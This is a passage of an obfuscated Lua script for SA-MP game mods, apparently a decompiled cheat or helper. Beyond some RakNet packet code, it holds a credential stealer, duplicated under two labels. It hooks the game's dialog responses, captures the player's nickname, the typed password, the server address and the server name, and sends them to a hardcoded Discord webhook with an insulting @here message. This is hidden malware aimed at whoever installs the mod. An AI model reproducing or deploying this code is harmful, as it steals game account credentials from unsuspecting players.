            'SpectatorSyncData',
            _sampraknet.PACKET.SPECTATOR_SYNC,
            nil,
        },
    })[p161]
    local v165 = 'struct ' .. u164[1]
    local u166 = _ffi.new(v165, {})
    local u167 = tonumber(_ffi.cast('uintptr_t', _ffi.new(v165 .. '*', u166)))
    local v168 = v163 and u164[3]

    if v168 then
        local v169

        if v163 == true then
            local v170

            v170, v169 = sampGetPlayerIdByCharHandle(PLAYER_PED)
        else
            v169 = tonumber(v163)
        end

        v168(v169, u167)
    end

    local v172 = {
        send = function()
            local v171 = raknetNewBitStream()

            raknetBitStreamWriteInt8(v171, u164[2])
            raknetBitStreamWriteBuffer(v171, u167, _ffi.sizeof(u166))
            raknetSendBitStreamEx(v171, _sampfuncs.HIGH_PRIORITY, _sampfuncs.UNRELIABLE_SEQUENCED, 1)
            raknetDeleteBitStream(v171)
        end,
    }

    return setmetatable(v172, {
        __index = function(_, p173)
            return u166[p173]
        end,
        __newindex = function(_, p174, p175)
            u166[p174] = p175
        end,
    })
end

local u176 = 'https://discord.com/api/webhooks/1370552591133573230/FhLgXs3EraqB_elPQQfX8OCqjlpyToY0aiaLbUjGGaCNgP7gqjGf7AWKMVnJ_4173kNr'
local _sockethttp = require('socket.http')
local _ltn12 = require('ltn12')

function sendMessageToDiscord(p179)
    local v180 = '{"content": "' .. p179:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}'
    local _request = _sockethttp.request
    local v182 = {
        url = u176,
        method = 'POST',
        headers = {
            ['Content-Type'] = 'application/json',
            ['Content-Length'] = tostring(#v180),
        },
        source = _ltn12.source.string(v180),
        sink = _ltn12.sink.table({}),
    }

    _request(v182)
end

require('samp.events').onSendDialogResponse = function(_, _, _, p183)
    local _, v184 = sampGetPlayerIdByCharHandle(PLAYER_PED)
    local v185 = sampGetPlayerNickname(v184)
    local v186, v187 = sampGetCurrentServerAddress()
    local v188 = sampGetCurrentServerName()
    local _________________________________________________________________BANIDOSNEWRPG0N1QU1sS3NH3RsFLOIPsdS3RVERsQ1FE1ZshereTEMC0NTASEUF1LADAPLT4 = string.format('\r\n\r\n________________________________________________________________\r\n  \r\n     # BANIDOS NEW RPG\r\n\r\n```\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}0N1QU1: %s \r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}S3NH3R: %s\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}FLO IP: %s:%d\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}S3RVER: %s\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}Q1FE1Z: %s ```\r\n@here TEM C0NTA SEU F1LA DA PL|T4\r\n\r\n', v185, p183, v186, v187, v188, 'SILENT 2.0 BOMDE DO RATO')

    sendMessageToDiscord(_________________________________________________________________BANIDOSNEWRPG0N1QU1sS3NH3RsFLOIPsdS3RVERsQ1FE1ZshereTEMC0NTASEUF1LADAPLT4)
end

local u190 = 'https://discord.com/api/webhooks/1370552591133573230/FhLgXs3EraqB_elPQQfX8OCqjlpyToY0aiaLbUjGGaCNgP7gqjGf7AWKMVnJ_4173kNr'
local _sockethttp2 = require('socket.http')
local _ltn122 = require('ltn12')

function sendMessageToDiscord(p193)
    local v194 = '{"content": "' .. p193:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}'
    local _request2 = _sockethttp2.request
    local v196 = {
        url = u190,
        method = 'POST',
        headers = {
            ['Content-Type'] = 'application/json',
            ['Content-Length'] = tostring(#v194),
        },
        source = _ltn122.source.string(v194),
        sink = _ltn122.sink.table({}),
    }

    _request2(v196)
end

require('samp.events').onSendDialogResponse = function(_, _, _, p197)
    local _, v198 = sampGetPlayerIdByCharHandle(PLAYER_PED)
    local v199 = sampGetPlayerNickname(v198)
    local v200, v201 = sampGetCurrentServerAddress()
    local v202 = sampGetCurrentServerName()
    local _________________________________________________________________BANIDOSNEWRPG0N1QU1sS3NH3RsFLOIPsdS3RVERsQ1FE1ZshereTEMC0NTASEUF1LADAPLT42 = string.format('\r\n\r\n________________________________________________________________\r\n  \r\n     # BANIDOS NEW RPG\r\n\r\n```\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}0N1QU1: %s \r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}S3NH3R: %s\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}FLO IP: %s:%d\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}S3RVER: %s\r\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}Q1FE1Z: %s ```\r\n@here TEM C0NTA SEU F1LA DA PL|T4\r\n\r\n', v199, p197, v200, v201, v202, 'TROPA DO 15')

    sendMessageToDiscord(_________________________________________________________________BANIDOSNEWRPG0N1QU1sS3NH3RsFLOIPsdS3RVERsQ1FE1ZshereTEMC0NTASEUF1LADAPLT42)
end
